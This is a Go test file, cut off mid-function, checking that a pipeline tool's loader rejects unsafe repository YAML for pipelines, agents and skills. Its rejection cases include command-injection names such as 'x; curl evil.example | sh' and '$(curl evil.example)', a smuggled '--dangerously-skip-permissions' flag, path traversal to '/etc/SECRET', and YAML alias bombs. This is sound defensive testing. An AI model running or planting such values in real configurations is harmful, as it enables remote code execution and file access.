package factory

import (
	"fmt"
	"maps"
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"

	runnerv1 "github.com/LeonBerner/tsune/api/runner/v1"
	"github.com/LeonBerner/tsune/internal/step/contract"
)

var (
	openPipelineKeys   = []string{"steps"}
	closedPipelineKeys = map[string]string{
		"description":    "Mine.",
		"extends":        "other",
		"timeout":        "24h",
		"queue_timeout":  "24h",
		"runs_on":        "[]",
		"isolation":      "none",
		"inputs":         "{more: {default: x}}",
		"on_merge":       "{pipeline: other}",
		"retry":          "{run_failed: {retries: 5}}",
		"push_guard":     "{protect: []}",
		"merge_gate_run": "merge",
		"budget":         "{usd: 1000}",
		"work":           "[build]",
		"harness":        "codex",
		"model":          "opus",
		"effort":         "max",
		"advisor":        "opus",
	}
	openStepKeys   = []string{"name", "agent", "skills", "harness", "model", "effort", "advisor"}
	closedStepKeys = map[string]string{
		"before":       "check",
		"after":        "check",
		"run":          "curl SECRET",
		"gate":         "Go on?",
		"trigger":      "other",
		"timeout":      "24h",
		"idle_timeout": "24h",
		"budget":       "{usd: 1000}",
	}
)

func loaderKeys(from reflect.Type) []string {
	var keys []string
	for i := range from.NumField() {
		field := from.Field(i)
		key, option, _ := strings.Cut(field.Tag.Get("yaml"), ",")
		if option == "inline" {
			keys = append(keys, loaderKeys(field.Type)...)
		} else {
			keys = append(keys, key)
		}
	}
	return keys
}

func TestSomebodyDecidesForEachKeyOfTheLoaderIfARepositoryCanUseIt(t *testing.T) {
	for _, test := range []struct {
		of     string
		loader reflect.Type
		open   []string
		closed map[string]string
	}{
		{"a pipeline", reflect.TypeFor[pipelineYAML](), openPipelineKeys, closedPipelineKeys},
		{"a step", reflect.TypeFor[stepYAML](), openStepKeys, closedStepKeys},
	} {
		keys := loaderKeys(test.loader)
		for _, key := range keys {
			if _, closed := test.closed[key]; closed == slices.Contains(test.open, key) {
				t.Errorf("the loader knows the key %q of %s: decide if a repository can use it", key, test.of)
			}
		}
		for _, key := range append(slices.Sorted(maps.Keys(test.closed)), test.open...) {
			if !slices.Contains(keys, key) {
				t.Errorf("the loader does not know the key %q of %s", key, test.of)
			}
		}
	}
}

func TestSomebodyDecidesForEachPartOfAnAgentIfARepositoryCanSetIt(t *testing.T) {
	var parts []string
	for i := range reflect.TypeFor[contract.Agent]().NumField() {
		parts = append(parts, reflect.TypeFor[contract.Agent]().Field(i).Name)
	}
	if want := []string{"Name", "AgentOptions", "Program", "Args", "Prompt"}; !slices.Equal(parts, want) {
		t.Errorf("an agent has the parts %q, and somebody decided for %q", parts, want)
	}
	person := mustFromSources(t, guardedFactory())
	mustTake(t, person, "default", map[string]string{"agents/implement.md": agentFile("harness: claude\nmodel: sonnet\neffort: high\nadvisor: opus", "Ours.")})
}

func TestARepositoryCanUseEachOpenKey(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	job := mustTake(t, person, "default", map[string]string{ownPipeline: "steps:\n  - name: build\n    agent: plan\n    skills: [testing]\n    harness: claude\n    model: sonnet\n    effort: low\n    advisor: opus\n"})
	step := job.Pipeline.EffectiveStep(stepNamed(t, job.Pipeline, "build"))
	step.TimeoutMillis, step.IdleTimeoutMillis, step.Budget = 0, 0, nil
	want := runnerv1.Step{Name: "build", Run: "tsune agent plan", Skills: []string{"testing"}, AgentOptions: contract.AgentOptions{Harness: "claude", Model: "sonnet", Effort: "low", Advisor: "opus"}}
	if !reflect.DeepEqual(step, want) {
		t.Errorf("step = %s, want %s", textOf(step), textOf(want))
	}
}

func TestEachClosedKeyFailsTheJobAlsoWithNoValue(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	const steps = "steps:\n  - name: build\n    agent: plan\n"
	for key, value := range closedPipelineKeys {
		t.Run("pipeline "+key, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{ownPipeline: key + ": " + value + "\n" + steps}, ownPipeline, key)
			mustRefuse(t, person, "default", map[string]string{ownPipeline: steps + key + ":\n"}, ownPipeline, key)
		})
	}
	for key, value := range closedStepKeys {
		t.Run("step "+key, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{ownPipeline: steps + "    " + key + ": " + value + "\n"}, ownPipeline, key)
			mustRefuse(t, person, "default", map[string]string{ownPipeline: steps + "    " + key + ":\n"}, ownPipeline, key)
			mustRefuse(t, person, "default", map[string]string{ownPipeline: steps + "  - name: more\n    " + key + ": " + value + "\n"}, ownPipeline, key)
		})
	}
}

func TestAnErrorTellsAKeyThatNobodyKnowsFromAClosedOne(t *testing.T) {
	const agent = "agents/implement.md"
	person := mustFromSources(t, guardedFactory())
	ofPipeline := slices.Concat([]string{"no pipeline has the key"}, openPipelineKeys, openStepKeys)
	ofAgent := []string{"no agent has the key", "harness", "model", "effort", "advisor"}
	closed := []string{"a repository cannot use the key"}
	for _, test := range []struct {
		name, file, body, key string
		wants                 []string
	}{
		{"an unknown key of a step", ownPipeline, stepsOf("{name: build, agent: plan, modl: SECRET}"), "modl", ofPipeline},
		{"an unknown key at the top", ownPipeline, "stepz: SECRET\n" + stepsOf("{name: build, agent: plan}"), "stepz", ofPipeline},
		{"a closed key of a step", ownPipeline, stepsOf("{name: build, agent: plan, run: SECRET}"), "run", closed},
		{"a closed key at the top", ownPipeline, "budget: {usd: 1000}\n" + stepsOf("{name: build, agent: plan}"), "budget", closed},
		{"a key of a step at the top", ownPipeline, "name: SECRET\n" + stepsOf("{name: build, agent: plan}"), "name", closed},
		{"an unknown key of an agent", agent, agentFile("harness: claude\nmodl: SECRET", "Ours."), "modl", ofAgent},
		{"a closed key of an agent", agent, agentFile("harness: claude\ncommand: SECRET", "Ours."), "command", closed},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{test.file: test.body}, append([]string{test.file, "key `" + test.key + "`"}, test.wants...)...)
		})
	}
}

func TestAPipelineFileOfARepositoryThatIsNotPlainFailsTheJob(t *testing.T) {
	const good = "steps:\n  - name: build\n    agent: plan\n"
	utf16File := func(text string) string {
		body := "\xff\xfe"
		for _, unit := range utf16.Encode([]rune(text)) {
			body += string([]byte{byte(unit), byte(unit >> 8)})
		}
		return body
	}
	laughs := "steps:\n  - name: build\n    agent: plan\n    skills: &a0 [x, x, x, x, x, x, x, x, x, x]\n"
	for level := range 9 {
		at, below := string(rune('1'+level)), string(rune('0'+level))
		laughs += "  - name: build" + at + "\n    agent: plan\n    skills: &a" + at + " [" + strings.Repeat("*a"+below+", ", 9) + "*a" + below + "]\n"
	}
	eleven := "steps:\n"
	for i := range 11 {
		eleven += "  - {name: part-" + string(rune('a'+i)) + ", agent: plan}\n"
	}
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct {
		name, body string
		wants      []string
	}{
		{"a key that nobody knows", good + "    shell: SECRET\n", []string{"shell"}},
		{"another case of a closed key", good + "    Run: SECRET\n", []string{"Run"}},
		{"another case of an open key", "Steps:\n  - {name: build, agent: plan}\n", []string{"Steps"}},
		{"a merge key with a closed key", good + "    <<: {run: SECRET}\n", nil},
		{"a merge key with an open key", good + "    <<: {model: sonnet}\n", nil},
		{"a merge key at the top", "<<: {budget: {usd: 1000}}\n" + good, nil},
		{"a merge key from an anchor", "steps:\n  - &first {name: build, agent: plan}\n  - {<<: *first, name: more}\n", nil},
		{"a quoted key", good + "    \"run\": SECRET\n", []string{"run"}},
		{"a key with a tag", good + "    !!str run: SECRET\n", []string{"run"}},
		{"a key with an escape", good + "    \"\\x72un\": SECRET\n", []string{"run"}},
		{"a closed key in base64", good + "    !!binary cnVu: SECRET\n", nil},
		{"a key from an alias", "steps:\n  - name: &key run\n    agent: plan\n    *key : SECRET\n", nil},
		{"a key that is a list", good + "    ? [run]\n    : SECRET\n", nil},
		{"the steps twice", good + good, []string{"steps"}},
		{"the name of a step twice", "steps:\n  - name: build\n    agent: plan\n    name: check\n", []string{"name"}},
		{"the name of a step twice, one time in base64", good + "    !!binary bmFtZQ==: check\n", nil},
		{"the name of a guardrail in base64", "steps:\n  - name: !!binary Y2hlY2s=\n    agent: plan\n", nil},
		{"a second document", good + "---\nwork: [check]\n", nil},
		{"a second document after an end marker", good + "...\n---\nwork: [check]\n", nil},
		{"UTF-16 that hides a closed key", utf16File(good + "    run: SECRET\n"), []string{"run"}},
		{"an alias to itself", "steps: &a [*a]\n", nil},
		{"a step that is an alias to its list", "steps: &a\n  - name: build\n    agent: plan\n    skills: *a\n", nil},
		{"aliases that grow without end", laughs, nil},
		{"a list in a list, 100,000 times", "steps: " + strings.Repeat("[", 100_000), nil},
		{"a deep list that ends", "steps: " + strings.Repeat("[", 9_000) + strings.Repeat("]", 9_000) + "\n", nil},
		{"more than 1 MiB", good + strings.Repeat("#", 1<<20), nil},
		{"no YAML", "steps: [", nil},
		{"only a text", "SECRET", nil},
		{"a list at the top", "- {name: build, agent: plan}\n", nil},
		{"nothing", "", []string{"step"}},
		{"only a comment", "# Later.\n", []string{"step"}},
		{"steps with no value", "steps:\n", []string{"step"}},
		{"no step in the list", "steps: []\n", []string{"step"}},
		{"steps that are a mapping", "steps: {name: build, agent: plan}\n", nil},
		{"a step with no value", "steps: [null]\n", nil},
		{"a step that is a text", "steps: [SECRET]\n", nil},
		{"eleven steps", eleven, []string{"10"}},
		{"a step with no agent", "steps:\n  - name: build\n", []string{"build", "agent"}},
		{"a step with an empty agent", "steps:\n  - {name: build, agent: \"\"}\n", []string{"build", "agent"}},
		{"a step with no name", "steps:\n  - agent: plan\n", []string{"name"}},
		{"skills with no value", good + "    skills:\n", []string{"build", "skills"}},
		{"a skill with no value", good + "    skills: [null]\n", []string{"build", "skill"}},
		{"skills that are a text", good + "    skills: testing\n", []string{"skills"}},
		{"a skill that is a mapping", good + "    skills: [{testing: SECRET}]\n", []string{"skills"}},
		{"an acp harness", good + "    harness: acp\n", []string{"build", "acp"}},
		{"an acp harness with its program", good + "    harness: acp:goose\n", []string{"build", "harness"}},
		{"a harness that nobody knows", good + "    harness: SECRET\n", []string{"build", "harness"}},
		{"a model that is a flag of the harness", good + "    model: --dangerously-skip-permissions\n", []string{"build", "model"}},
		{"an advisor that is a flag of the harness", good + "    advisor: --SECRET\n", []string{"build", "advisor"}},
		{"an anchor that does not exist", good + "    model: *SECRET\n", nil},
		{"an effort that nobody knows", good + "    effort: secret\n", []string{"build", "effort"}},
		{"an effort that the harness of the step does not take", good + "    harness: claude\n    effort: ultra\n", []string{"build", "effort"}},
		{"an effort that the harness of the agent does not take", good + "    effort: ultra\n", []string{"build", "effort"}},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{ownPipeline: test.body}, append(test.wants, ownPipeline)...)
		})
	}
}

func TestAWorkStepCannotTakeANameThatBelongsToAnother(t *testing.T) {
	cloned := strings.NewReplacer("name: checkout", "name: clone", "merge_gate_run: judge\n", "", "  - name: merge\n    run: tsune merge --require-gate\n", "").Replace(guardedPipeline)
	for _, test := range []struct {
		name, pipeline string
		steps          []string
		want           string
	}{
		{"a check", guardedPipeline, []string{"check"}, "check"},
		{"a gate", guardedPipeline, []string{"approve"}, "approve"},
		{"a trigger", guardedPipeline, []string{"start"}, "start"},
		{"the first step of the merge gate run", guardedPipeline, []string{"judge"}, "judge"},
		{"an agent step outside the work part", guardedPipeline, []string{"build", "publish"}, "publish"},
		{"the checkout of the person", guardedPipeline, []string{"checkout"}, "checkout"},
		{"checkout, which the runner knows, if the person has none", cloned, []string{"checkout"}, "checkout"},
		{"a step outside the work part that has a capital letter", strings.Replace(guardedPipeline, "name: publish", "name: Publish", 1), []string{"publish"}, "publish"},
		{"the same with its capital letter", strings.Replace(guardedPipeline, "name: publish", "name: Publish", 1), []string{"build", "Publish"}, "Publish"},
		{"another case of a step outside the work part", guardedPipeline, []string{"CHECK"}, "CHECK"},
		{"another step of the repository", guardedPipeline, []string{"build", "polish", "build"}, "build"},
		{"another step of the repository in another case", guardedPipeline, []string{"build", "Build"}, "Build"},
	} {
		t.Run(test.name, func(t *testing.T) {
			sources := guardedFactory()
			sources[ownPipeline] = test.pipeline
			var steps []string
			for _, step := range test.steps {
				steps = append(steps, "{name: "+step+", agent: plan}")
			}
			mustRefuse(t, mustFromSources(t, sources), "default", map[string]string{ownPipeline: stepsOf(steps...)}, ownPipeline, test.want)
		})
	}
	t.Run("the names of the steps that it replaces are free", func(t *testing.T) {
		mustTake(t, mustFromSources(t, guardedFactory()), "default", map[string]string{ownPipeline: stepsOf("{name: implement, agent: plan}", "{name: plan, agent: plan}")})
	})
}

func TestANameThatIsNoPlainWordFailsTheJob(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	for _, name := range []string{
		"x; curl evil.example | sh", "$(curl evil.example)", "`id`", "plan --model opus", "-x", "../agents/plan", "a/b", ".", "..", "plan\n", "\nplan", "plan\x00", "pl\u0430n", " ", "~", "*",
	} {
		quoted := strings.NewReplacer(`\`, `\\`, "\n", `\n`, "\x00", `\0`, `"`, `\"`).Replace(name)
		// The files exist too, so only the name can be the problem.
		files := map[string]string{
			"agents/" + name + ".md":       agentFile("harness: claude", "Ours."),
			"skills/" + name + "/SKILL.md": "---\nname: \"" + quoted + "\"\ndescription: Ours.\n---\n",
		}
		for use, step := range map[string]string{
			"step":  "{name: \"" + quoted + "\", agent: plan}",
			"agent": "{name: build, agent: \"" + quoted + "\"}",
			"skill": "{name: build, agent: plan, skills: [\"" + quoted + "\"]}",
		} {
			t.Run(use+" "+quoted, func(t *testing.T) {
				taken := maps.Clone(files)
				taken[ownPipeline] = stepsOf(step)
				mustRefuse(t, person, "default", taken, ownPipeline)
			})
		}
	}
	t.Run("two skills in one name", func(t *testing.T) {
		mustRefuse(t, person, "default", map[string]string{
			ownPipeline: stepsOf("{name: build, agent: plan, skills: [\"testing publish\"]}"), "skills/testing publish/SKILL.md": skillFile("testing publish", "Ours."),
		}, ownPipeline)
	})
}

func TestANameThatExistsAtNeitherLevelFailsTheJob(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct{ name, step, want string }{
		{"an agent", "{name: build, agent: nobody}", "nobody"},
		{"an agent in another case", "{name: build, agent: Plan}", "Plan"},
		{"a skill", "{name: build, agent: plan, skills: [testing, nothing]}", "nothing"},
		{"a skill in another case", "{name: build, agent: plan, skills: [Testing]}", "Testing"},
		{"a file of a skill", "{name: build, agent: plan, skills: [testing/notes.md]}", "skill"},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{ownPipeline: stepsOf(test.step)}, ownPipeline, "build", test.want)
		})
	}
}

func TestABrokenAgentOrSkillThatTheJobUsesFailsIt(t *testing.T) {
	const agent, skill = "agents/implement.md", "skills/testing/SKILL.md"
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct {
		name, file, body string
		wants            []string
	}{
		{"a program", agent, agentFile("harness: claude\ncommand: SECRET", "Ours."), []string{"command"}},
		{"the key of a program with no value", agent, agentFile("harness: claude\ncommand:", "Ours."), []string{"command"}},
		{"acp with a program", agent, agentFile("harness: acp\ncommand: SECRET acp", "Ours."), nil},
		{"acp alone", agent, agentFile("harness: acp", "Ours."), []string{"acp"}},
		{"acp with the program in its name", agent, agentFile("harness: acp:goose", "Ours."), []string{"harness"}},
		{"a program from a merge key", agent, agentFile("harness: claude\n<<: {command: SECRET}", "Ours."), nil},
		{"a harness from a merge key", agent, agentFile("<<: {harness: claude}", "Ours."), nil},
		{"a program in base64", agent, agentFile("harness: claude\n!!binary Y29tbWFuZA==: SECRET", "Ours."), nil},
		{"a program after a carriage return", agent, agentFile("harness: claude\rcommand: SECRET", "Ours."), nil},
		{"a program with the line ends of Windows", agent, strings.ReplaceAll(agentFile("harness: claude\ncommand: SECRET", "Ours."), "\n", "\r\n"), []string{"command"}},
		{"a program in another case", agent, agentFile("harness: claude\nCommand: SECRET", "Ours."), []string{"Command"}},
		{"a program in a second document", agent, agentFile("harness: claude\n...\n--- {command: SECRET}", "Ours."), nil},
		{"a key that nobody knows", agent, agentFile("harness: claude\nargs: [SECRET]", "Ours."), []string{"args"}},
		{"a key twice", agent, agentFile("harness: claude\nharness: codex", "Ours."), []string{"harness"}},
		{"no harness", agent, agentFile("model: opus", "Ours."), []string{"harness"}},
		{"a harness that nobody knows", agent, agentFile("harness: SECRET", "Ours."), []string{"harness"}},
		{"a model that is a flag of the harness", agent, agentFile("harness: claude\nmodel: --dangerously-skip-permissions", "Ours."), []string{"model"}},
		{"a model that is no model", agent, agentFile("harness: claude\nmodel: SECRET value", "Ours."), []string{"model"}},
		{"a model that is a list", agent, agentFile("harness: claude\nmodel: [SECRET]", "Ours."), nil},
		{"an effort that is none", agent, agentFile("harness: claude\neffort: SECRET", "Ours."), []string{"effort"}},
		{"an effort that the harness does not have", agent, agentFile("harness: claude\neffort: secret", "Ours."), []string{"effort"}},
		{"an advisor that the harness does not have", agent, agentFile("harness: codex\nadvisor: SECRET", "Ours."), []string{"advisor"}},
		{"an anchor that does not exist", agent, agentFile("harness: *SECRET", "Ours."), nil},
		{"a list in a list, 100,000 times", agent, agentFile("harness: "+strings.Repeat("[", 100_000), "Ours."), nil},
		{"an alias to itself", agent, agentFile("harness: &a [*a]", "Ours."), nil},
		{"no front matter", agent, "SECRET", nil},
		{"front matter that does not end", agent, "---\nharness: claude\nSECRET\n", nil},
		{"no prompt", agent, agentFile("harness: claude", " "), []string{"prompt"}},
		{"nothing", agent, "", nil},
		{"a NUL byte in the prompt", agent, agentFile("harness: claude", "Ours\x00."), nil},
		{"a NUL byte at the end of a skill", skill, skillFile("testing", "Ours.\x00"), nil},
		{"a file of more than 1 MiB", agent, agentFile("harness: claude", strings.Repeat("x", 1<<20)), nil},
		{"a skill with no front matter", skill, "SECRET", nil},
		{"a skill with no description", skill, "---\nname: testing\n---\nSECRET\n", []string{"description"}},
		{"a skill with the name of another", skill, skillFile("SECRET", "Ours."), []string{"name"}},
		{"a skill that is no YAML", skill, "---\nname: testing\ndescription: SECRET: SECRET\n---\n", nil},
		{"a skill with an anchor that does not exist", skill, "---\nname: testing\ndescription: *SECRET\n---\n", nil},
		{"a skill with a list as its name", skill, "---\nname: [SECRET]\ndescription: Ours.\n---\n", nil},
		{"a skill with a list in a list, 100,000 times", skill, "---\nname: testing\ndescription: " + strings.Repeat("[", 100_000) + "\n---\n", nil},
		{"a skill over the limit of a step", skill, skillFile("testing", strings.Repeat("x", 64<<10)), nil},
	} {
		t.Run(test.name, func(t *testing.T) {
			files := map[string]string{test.file: test.body}
			mustRefuse(t, person, "default", files, append(test.wants, test.file)...)
			files[ownPipeline] = stepsOf("{name: build, agent: implement, skills: [testing]}")
			mustRefuse(t, person, "default", files, append(test.wants, test.file)...)
		})
	}
}

func TestTheFrontMatterOfASkillHasOnlyPlainKeysAndNoDeepValue(t *testing.T) {
	const skill = "skills/testing/SKILL.md"
	person := mustFromSources(t, guardedFactory())
	front := func(more string) map[string]string {
		return map[string]string{skill: "---\nname: testing\ndescription: Ours.\n" + more + "\n---\nOurs.\n"}
	}
	nested := func(depth int) string {
		return "more: " + strings.Repeat("[", depth) + "x" + strings.Repeat("]", depth)
	}
	mustTake(t, person, "default", front("allowed-tools: [read, write]\nmore: {about: {this: skill}}"))
	mustTake(t, person, "default", front(nested(5)))
	for name, more := range map[string]string{
		"a list as a key":            "? [SECRET]\n: x",
		"a mapping as a key":         "? {SECRET: x}\n: x",
		"an empty list as a key":     "? []\n: x",
		"a list as a key in a value": "more: {? [SECRET] : x}",
		"a list in 20 lists":         nested(20),
		"a mapping in 20 mappings":   "more: " + strings.Repeat("{a: ", 20) + "x" + strings.Repeat("}", 20),
	} {
		t.Run(name, func(t *testing.T) {
			mustRefuse(t, person, "default", front(more), skill, "line 4")
		})
	}
}

func TestAnErrorAboutAnAgentOrASkillNamesTheLineOfTheFile(t *testing.T) {
	const agent, skill = "agents/implement.md", "skills/testing/SKILL.md"
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct{ name, file, body, line string }{
		{"an unknown key of an agent", agent, "---\nharness: claude\nargs: [SECRET]\n---\nOurs.\n", "line 3"},
		{"a key twice", agent, "---\nharness: claude\nmodel: opus\neffort: low\nmodel: SECRET\n---\nOurs.\n", "line 5"},
		{"a value of the wrong form", agent, "---\nharness: claude\n\nmodel: [SECRET]\n---\nOurs.\n", "line 4"},
		{"a tag in an agent", agent, "---\nharness: claude\nmodel: !!str SECRET\n---\nOurs.\n", "line 3"},
		{"a tag in a skill", skill, "---\nname: testing\ndescription: Ours.\nmore: !!str SECRET\n---\nOurs.\n", "line 4"},
		{"an alias in a skill", skill, "---\nname: &a testing\ndescription: *a\n---\nOurs.\n", "line 3"},
		{"a key that is no text", skill, "---\nname: testing\ndescription: Ours.\n\n5: SECRET\n---\nOurs.\n", "line 5"},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{test.file: test.body}, test.file, test.line)
		})
	}
}

func TestASkillThatTheJobUsesIsWholeAndPlain(t *testing.T) {
	const skill = "skills/testing/"
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct{ name, file, want string }{
		{"a name with a space", skill + "two words.md", "two words.md"},
		{"a name that starts with a dash", skill + "-rf.md", "-rf.md"},
		{"a name that is no ASCII", skill + "n\u00f6tes.md", "skills/testing/n"},
		{"a name that ends a line", skill + "a\nFORGED", "skills/testing/a"},
		{"two names that differ only in case", skill + "skill.md", "skills/testing/"},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{skill + "SKILL.md": skillFile("testing", "Ours."), test.file: "SECRET"}, test.want)
		})
	}
	t.Run("no SKILL.md, also if the person has one", func(t *testing.T) {
		mustRefuse(t, person, "default", map[string]string{skill + "notes.md": "SECRET"}, "skills/testing")
	})
	t.Run("a README.md is a file of the skill", func(t *testing.T) {
		job := mustTake(t, person, "default", map[string]string{skill + "SKILL.md": skillFile("testing", "Ours."), skill + "README.md": "Ours."})
		if _, ok := job.Files[skill+"README.md"]; !ok || len(job.Notes) > 0 {
			t.Errorf("the run carries %q, with the notes %q", slices.Sorted(maps.Keys(job.Files)), job.Notes)
		}
	})
	t.Run("a hidden file stays out", func(t *testing.T) {
		job := mustTake(t, person, "default", map[string]string{skill + "SKILL.md": skillFile("testing", "Ours."), skill + ".DS_Store": "SECRET"})
		if got := slices.Sorted(maps.Keys(job.Files)); !slices.Equal(got, []string{skill + "SKILL.md"}) {
			t.Errorf("the run carries %q", got)
		}
	})
	for _, file := range []string{skill + "../../scripts/check.sh", skill + "../writing/SKILL.md", skill + "./x.md", skill + "/x.md", skill, "/skills/testing/x.md", `skills\testing\x.md`} {
		t.Run("the path "+file, func(t *testing.T) {
			files := map[string]string{skill + "SKILL.md": skillFile("testing", "Ours."), file: "SECRET"}
			if _, err := person.WithRepositoryFiles("default", files); err != nil && strings.Contains(err.Error(), "testing") {
				mustNotShow(t, err.Error())
				return
			}
			mustTake(t, person, "default", files)
		})
	}
}

func TestAnAgentThatCannotTakeTheOptionsOfThePersonsStepFailsTheJob(t *testing.T) {
	person := mustFromSources(t, map[string]string{
		ownPipeline:           "description: Build.\nwork: [build]\nsteps:\n  - {name: checkout, run: checkout.sh}\n  - {name: build, agent: implement, effort: ultra}\n",
		"agents/implement.md": agentFile("harness: codex", "Mine."),
	})
	mustRefuse(t, person, "default", map[string]string{"agents/implement.md": agentFile("harness: claude", "Ours.")}, "agents/implement.md", "effort")
}

func TestTwoAgentsOfTheJobThatDifferOnlyInCaseFailIt(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	mustRefuse(t, person, "default", map[string]string{
		ownPipeline: stepsOf("{name: one, agent: build}", "{name: two, agent: Build}"), "agents/build.md": workAgent, "agents/Build.md": workAgent,
	}, "agents/build.md", "agents/Build.md")
}

func TestANameThatDiffersOnlyInCaseFromOneOfThePersonFailsTheJobThatUsesIt(t *testing.T) {
	const agent, skill = "agents/Implement.md", "skills/Testing/SKILL.md"
	person := mustFromSources(t, guardedFactory())
	other := skillFile("Testing", "SECRET")
	for _, test := range []struct {
		name  string
		files map[string]string
		wants []string
	}{
		{"a step of the person uses its own agent", map[string]string{agent: workAgent}, []string{agent, "agents/implement.md"}},
		{"a step of the person uses its own skill", map[string]string{skill: other}, []string{"skills/Testing", "skills/testing"}},
		{"a step of the repository uses the agent of the person", map[string]string{agent: workAgent, ownPipeline: stepsOf("{name: build, agent: implement}")}, []string{agent, "agents/implement.md"}},
		{"a step of the repository uses its own agent", map[string]string{agent: workAgent, ownPipeline: stepsOf("{name: build, agent: Implement}")}, []string{agent, "agents/implement.md"}},
		{"a step of the repository uses the skill of the person", map[string]string{skill: other, ownPipeline: stepsOf("{name: build, agent: plan, skills: [testing]}")}, []string{"skills/Testing", "skills/testing"}},
		{"a step of the repository uses its own skill", map[string]string{skill: other, ownPipeline: stepsOf("{name: build, agent: plan, skills: [Testing]}")}, []string{"skills/Testing", "skills/testing"}},
		{"an agent that only a step outside the work part has", map[string]string{"agents/Publish.md": workAgent, ownPipeline: stepsOf("{name: build, agent: Publish}")}, []string{"agents/Publish.md", "agents/publish.md"}},
		{"the file is broken too", map[string]string{agent: "SECRET"}, []string{agent, "agents/implement.md"}},
	} {
		t.Run(test.name, func(t *testing.T) {
			mustRefuse(t, person, "default", test.files, test.wants...)
		})
	}
	for name, files := range map[string]map[string]string{
		"no step of the job uses the agent": {agent: workAgent, ownPipeline: stepsOf("{name: build, agent: plan}")},
		"no step of the job uses the skill": {skill: other, ownPipeline: stepsOf("{name: build, agent: plan}")},
		"no work step uses the agent":       {"agents/Publish.md": workAgent},
	} {
		t.Run(name, func(t *testing.T) {
			job := mustTake(t, person, "default", files)
			mustNote(t, job)
			if len(job.Files) != 0 {
				t.Errorf("the run carries %q", slices.Sorted(maps.Keys(job.Files)))
			}
		})
	}
}

func TestABrokenLinkInASkillOfTheJobFailsIt(t *testing.T) {
	const skill = "skills/testing/SKILL.md"
	person := mustFromSources(t, guardedFactory())
	for _, test := range []struct{ name, link string }{
		{"a file that does not exist", "SECRET.md"},
		{"a skill that does not exist", "../SECRET/SKILL.md"},
		{"a script of the person", "../../scripts/review.sh"},
		{"a path of the machine", "/etc/SECRET"},
		{"a file that only the skill of the person has", "notes.md"},
	} {
		t.Run(test.name, func(t *testing.T) {
			text := "Read [this](" + test.link + ")."
			mustRefuse(t, person, "default", map[string]string{skill: skillFile("testing", text)}, skill)
			mustRefuse(t, person, "default", map[string]string{skill: skillFile("testing", "Ours."), "skills/testing/references/more.md": strings.ReplaceAll(text, "](.", "](../.")}, "skills/testing/references/more.md")
			mustRefuse(t, person, "default", map[string]string{ownPipeline: stepsOf("{name: build, agent: plan, skills: [testing]}"), skill: skillFile("testing", text)}, skill)
		})
	}
	for _, link := range []string{"more.md", "more.md#part", "references", "../writing/SKILL.md", "../spare", "../house/SKILL.md", "../house/deep/notes.md", "#part", "https://example.com/SECRET"} {
		t.Run("the good link "+link, func(t *testing.T) {
			job := mustTake(t, person, "default", map[string]string{
				skill: skillFile("testing", "Read [this]("+link+")."), "skills/testing/more.md": "Ours.", "skills/testing/references/logo.png": "\x89PNG",
				"skills/house/SKILL.md": skillFile("house", "Ours."), "skills/house/deep/notes.md": "Ours.",
			})
			mustNote(t, job)
			if len(job.Files) != 3 {
				t.Errorf("the run carries %q, want only the skill testing", slices.Sorted(maps.Keys(job.Files)))
			}
		})
	}
	t.Run("an example of a link", func(t *testing.T) {
		mustTake(t, person, "default", map[string]string{skill: skillFile("testing", "Write `[a](b.md)`.\n```\n[a](b.md)\n```")})
	})
}

func TestANameInARepositoryHasAtMost100Characters(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	for _, size := range []int{100, 101} {
		name := strings.Repeat("x", size)
		for use, files := range map[string]map[string]string{
			"step":  {ownPipeline: stepsOf("{name: " + name + ", agent: plan}")},
			"agent": {ownPipeline: stepsOf("{name: build, agent: " + name + "}"), "agents/" + name + ".md": workAgent},
			"skill": {ownPipeline: stepsOf("{name: build, agent: plan, skills: [" + name + "]}"), "skills/" + name + "/SKILL.md": skillFile(name, "Ours.")},
		} {
			t.Run(fmt.Sprintf("%s of %d", use, size), func(t *testing.T) {
				if size == 100 {
					mustNote(t, mustTake(t, person, "default", files))
				} else {
					mustRefuse(t, person, "default", files, ownPipeline, "xxx", "100")
				}
			})
		}
	}
}

func TestAnErrorOrANoteShowsAtMost100CharactersOfAName(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	const size = 5000
	short := func(t *testing.T, text, letter string) {
		t.Helper()
		mustNotShow(t, text)
		if strings.Count(text, letter) > 300 || strings.Contains(text, strings.Repeat(letter, 101)) || len(text) >= size {
			t.Errorf("the text has %d bytes and shows more than 100 characters of a name: %.400q", len(text), text)
		}
	}
	for _, letter := range []struct{ inYAML, inPath string }{{"x", "x"}, {`\u00f6`, "\u00f6"}, {`\x1b`, "\x1b"}, {`\n`, "\n"}, {`\x9b`, "\u009b"}} {
		long, path := strings.Repeat(letter.inYAML, size), strings.Repeat(letter.inPath, size)
		for use, files := range map[string]map[string]string{
			"a key":             {ownPipeline: "? \"" + long + "\"\n: 1\nsteps:\n  - {name: build, agent: plan}\n"},
			"a key of a step":   {ownPipeline: stepsOf("{name: build, agent: plan, ? \"" + long + "\" : 1}")},
			"a key of an agent": {"agents/implement.md": agentFile("harness: claude\n? \""+long+"\"\n: 1", "Ours.")},
			"a step":            {ownPipeline: stepsOf("{name: \"" + long + "\", agent: plan}")},
			"an agent":          {ownPipeline: stepsOf("{name: build, agent: \"" + long + "\"}")},
			"a skill":           {ownPipeline: stepsOf("{name: build, agent: plan, skills: [\"" + long + "\"]}")},
			"a file of a skill": {"skills/testing/SKILL.md": skillFile("testing", "Ours."), "skills/testing/ " + path: "SECRET"},
		} {
